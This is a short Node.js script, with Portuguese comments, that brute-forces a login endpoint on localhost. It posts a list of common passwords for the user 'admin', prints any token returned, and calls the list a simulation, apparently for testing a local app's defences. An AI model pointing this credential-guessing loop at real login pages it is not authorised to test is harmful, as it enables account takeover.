console.log("🚀 Script iniciado")
const axios = require('axios')

const URL = 'http://localhost:3000/login'
const USER = 'admin'

// lista de senhas erradas (simulação)
const passwords = [
  '123456',
  'senha123',
  'admin',
  'qwerty',
  '000000',
  'password',
  'abc123',
  'letmein',
  'senhaerrada'
]

async function attack() {
  console.log(' Iniciando ataque de brute force...\n')

  for (let i = 0; i < passwords.length; i++) {
    try {
      const response = await axios.post(URL, {
        username: USER,
        password: passwords[i]
      })

      console.log(`✅ SUCESSO! Senha encontrada: ${passwords[i]}`)
      console.log('Token:', response.data.token)
      break

    } catch (err) {
      console.log(`❌ Tentativa ${i + 1} falhou: ${passwords[i]}`)
    }

    // pequeno delay (simula comportamento mais real)
    await new Promise(resolve => setTimeout(resolve, 500))
  }

  console.log('\n Ataque finalizado')
}

attack()